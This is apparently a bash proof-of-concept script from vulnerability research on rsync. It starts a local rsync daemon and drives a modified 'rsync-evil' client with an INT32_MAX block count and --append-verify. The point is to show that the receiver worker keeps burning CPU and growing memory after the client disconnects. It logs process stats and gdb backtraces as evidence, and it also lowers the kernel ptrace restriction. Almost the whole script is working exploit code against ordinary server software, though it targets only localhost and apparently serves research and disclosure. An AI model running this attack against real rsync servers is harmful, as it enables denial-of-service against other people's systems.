#!/bin/bash
# Minimal, robust verification of case C: after the client is gone, the
# receiver worker keeps burning CPU and growing RSS. Filter by comm (not args),
# because ps truncates args in a non-tty session.
R=/root/vulnresearch
W=$R/work
P=$R/poc/rsync_r01
GOOD=$W/rsync-asan/rsync
EVIL=$W/rsync-evil/rsync
EV=$P/verify.txt
mkdir -p "$P/logs" "$P/dest_V"
[ -f "$P/src/basis.bin" ] || dd if=/dev/urandom of="$P/src/basis.bin" bs=1K count=1024 status=none
: > "$EV"
say(){ echo "$@" >> "$EV"; }
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=0:halt_on_error=0
export UBSAN_OPTIONS=halt_on_error=0
echo 0 > /proc/sys/kernel/yama/ptrace_scope 2>/dev/null

head -c 524288 "$P/src/basis.bin" > "$P/dest_V/basis.bin"
cat > "$P/rsyncd_V.conf" <<EOF
pid file = $P/rsyncd_V.pid
port = 8876
address = 127.0.0.1
use chroot = no
max connections = 4
log file = $P/logs/rsyncd_V.log
[test]
  path = $P/dest_V
  read only = no
  uid = root
  gid = root
EOF

"$GOOD" --daemon --config="$P/rsyncd_V.conf" --no-detach > "$P/logs/daemon_V.log" 2>&1 &
DPID=$!
sleep 2
say "DAEMON_PID=$DPID  BASIS_SIZE=524288  SOURCE_SIZE=1048576"
say "COMMAND: WB_EVIL_COUNT=INT32_MAX rsync-evil -a --no-W --append-verify --max-alloc=0 ..."

S=$(date +%s.%N)
timeout 10 env WB_EVIL_COUNT=2147483647 "$EVIL" -a --no-W --append-verify --max-alloc=0 \
    --port=8876 "$P/src/basis.bin" rsync://127.0.0.1/test/ > "$P/logs/client_V.log" 2>&1
CRC=$?
E=$(date +%s.%N)
say "CLIENT_RC=$CRC CLIENT_ELAPSED=$(awk -v a="$S" -v b="$E" 'BEGIN{printf "%.2f",b-a}')s (timeout=10s)"

say ""
say "--- t0 (immediately after client terminated) ---"
ps -eo pid,ppid,pcpu,rss,time,comm --sort=-pcpu | awk 'NR==1 || $6=="rsync"' | head -8 >> "$EV"
WPID=$(ps -eo pid,pcpu,comm --sort=-pcpu | awk '$3=="rsync" && $1!='"$DPID"' {print $1; exit}')
say "WORKER_PID=$WPID"
if [ -n "$WPID" ]; then
  say "--- gdb backtrace + receive_data locals ---"
  gdb -q -p "$WPID" -batch -ex "set pagination off" -ex "bt 6" \
      -ex "frame 3" -ex "p sum.flength" -ex "p sum.count" -ex "p sum.blength" \
      -ex "p j" -ex "p offset" >> "$EV" 2>&1
fi
sleep 5
say ""
say "--- t0+5s (client already gone) ---"
ps -eo pid,ppid,pcpu,rss,time,comm --sort=-pcpu | awk 'NR==1 || $6=="rsync"' | head -8 >> "$EV"
say ""
say "--- client log ---"
tail -6 "$P/logs/client_V.log" >> "$EV"
say "--- injection marker ---"
grep -h "WB_INJECT" "$P/logs/client_V.log" >> "$EV" 2>/dev/null

for p in $(pgrep -P "$DPID" 2>/dev/null); do kill -9 "$p" 2>/dev/null; done
kill -9 "$DPID" 2>/dev/null
sleep 1
say ""
say "LEFTOVER_RSYNC=$(ps -eo comm | grep -cx rsync)"
cat "$EV"
echo "VERIFY_DONE"
